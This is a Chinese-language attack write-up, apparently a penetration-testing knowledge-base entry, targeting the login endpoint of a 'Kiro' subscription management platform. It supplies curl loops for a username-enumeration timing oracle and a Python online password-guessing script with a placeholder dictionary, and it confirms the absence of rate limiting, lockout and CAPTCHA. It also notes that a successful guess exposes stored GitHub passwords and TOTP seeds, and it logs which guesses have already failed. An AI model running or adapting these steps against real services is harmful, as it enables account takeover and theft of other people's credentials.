# Kiro 订阅管理平台 /api/auth/login —— 认证防护缺失（用户名时间侧信道 + 零限速/零锁定/零验证码）

## 前置条件
- 目标 `http://<host>:8200` 可达，HTTP 明文直连；**无需 Cookie / Authorization / 任何已有凭据**。
- 出口必须直连：`curl --noproxy '*'` 或 python `urllib.request.build_opener(urllib.request.ProxyHandler({}))`。
  走平台 mitm 代理会引入数百 ms~2s 抖动，时间差判据直接废掉。
- 同一进程/连接池内先打 2~3 发暖连接丢弃，再正式取样；每名至少 5 发、交叉排列（A,B,A,B...），**取最小值**（最小值=纯分支耗时，最大值被抖动污染）。

## 端点契约
```http
POST /api/auth/login HTTP/1.1
Host: <host>:8200
Content-Type: application/x-www-form-urlencoded

username=<u>&password=<p>&grant_type=password
```
- 失败恒为 `401` / `37 B` / `{"detail":"用户名或密码错误"}` —— 成功与失败**同文案同长度**，文案与长度都不能用来枚举。
- 成功应返回 OAuth2 `access_token`（`/openapi.json` 的 `OAuth2PasswordBearer` 指定 tokenUrl 为本端点）。

## Step 1 用户名存在性时间侧信道
```bash
H=http://<host>:8200
# 真实用户基线
for i in 1 2 3 4 5; do
  curl -sS --noproxy '*' -o /dev/null \
    -w "real %{http_code} %{size_download} %{time_total}\n" \
    -d 'username=admin&password=x&grant_type=password' "$H/api/auth/login"
done
# 不存在用户基线
for i in 1 2 3 4 5; do
  curl -sS --noproxy '*' -o /dev/null \
    -w "fake %{http_code} %{size_download} %{time_total}\n" \
    -d 'username=zz_no_such_zz&password=x&grant_type=password' "$H/api/auth/login"
done
```
判据：
- 真实用户最小耗时 **0.28–1.28s**（进入口令 hash 校验分支）
- 不存在用户最小耗时 **0.023–0.030s**（短路返回）
- 比值约 **12x**，稳定可判

负面控制：再测 `root` / `test` / `kiro` 等候选名。若它们与「不存在用户」同分支（~0.023s），说明响应是逐用户真实处理、而非统一 WAF 延时；同时也反向证明这些账号名不存在，只有落入长分支的名字才是真实账号。

## Step 2 零限速 / 零锁定 / 零验证码
```python
import time, urllib.request, urllib.parse, urllib.error

URL = "http://<host>:8200/api/auth/login"

def shot(user, pw):
    data = urllib.parse.urlencode(
        {"username": user, "password": pw, "grant_type": "password"}).encode()
    req = urllib.request.Request(
        URL, data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded"})
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=15)
        code, body, hdrs = r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        code, body, hdrs = e.code, e.read(), dict(e.headers)
    return code, len(body), round(time.time() - t, 6), hdrs

pairs = [("admin", "123456"), ("admin", "P@ssw0rd"), ("admin", "Kiro@2025")]  # 换成你的字典
for i, (u, p) in enumerate(pairs, 1):
    code, n, dt, hdrs = shot(u, p)
    print(f"[{i:02d}] {u}/{p} -> {code} len={n} t={dt} "
          f"retry={hdrs.get('Retry-After')} "
          f"rl={[k for k in hdrs if k.lower().startswith('x-ratelimit')]}")
    time.sleep(0.55)
```
判据：N 发全部 `401` / `37 B`，且全程满足
- 零 `429`
- 零 `Retry-After`
- 零 `X-RateLimit-*`
- 零账号锁定文案
- 零验证码字段

⇒ 登录口无任何猜解防护，可在任意预算内串行/并发在线猜解。

若第 k 发出现 429 / Retry-After / 锁定文案 / 验证码 ⇒ 该实例有防护，本条不成立，改测「阈值 + 窗口」形态。

## Step 3 排除「接口裸奔」误判（必做对照）
```bash
curl -sS --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" \
  "$H/api/admin/accounts?page=1&page_size=1"
curl -sS --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" \
  "$H/api/auth/me"
```
期望均为 `401` / `40 B` / `{"detail":"未认证或登录已过期"}`。
⇒ 数据面鉴权中间件本身正确，唯一缺口在**登录前**的猜解防护，不是「后台接口裸奔」。

## 常见失败原因
1. **走了代理** —— 时延被抹平。先用假用户名确认基线能到 <50ms，否则整组数据作废。
2. **只看 body 不看时间** —— 该端点响应体恒 37B 完全同形，时间差是唯一判据。
3. **只测一发** —— 抖动会吃掉 12x 差异；必须多轮交叉取最小值。
4. **把 bcrypt 高 rounds 误判为卡死** —— 真实用户分支 0.5~2s 属正常现象。
5. **把「用户名不存在」的 0.023s 当成「服务端秒回=可能有 WAF」** —— 用同主机其他账号名做对照组即可区分。

## 证伪条件
- 同一账号在 ≤50 发内出现 429 / Retry-After / 锁定文案 / 验证码 → 防护存在。
- 存在与不存在用户的耗时分布重合（无 10 倍级差异）→ 无时间 oracle。

## 影响与延伸
- 该入口叠加 `/openapi.json` 匿名公开（约 51 KB）：`components.schemas.AccountDetailOut` 含 `github_pass` / `totp_secret` / `totp_now` / `profile_arn`（见 **kb#27620**），即后台托管成套 GitHub 明文口令 + TOTP 种子。登录口唯一账号可被无限速在线猜解，猜中即直达凭据池。
- `SettingsOut` 中存在配置项 `login_min_interval_sec`，但实测完全不生效（40 发 0.55s 间隔零阻断）。
- 口令侧已知全阴（同一字典别再重跑）：通用弱口令 20 组 + `kiro`/`Kiro` 系列年份主题变体 12 组 + 站点名/主域/子域主题变体 5 组 + `root/root`、`test/test`、`kiro/kiro` 交叉组，共 40 组全部 401。本条价值在「防护缺失判据 + 用户名 oracle」，不是现成口令卡。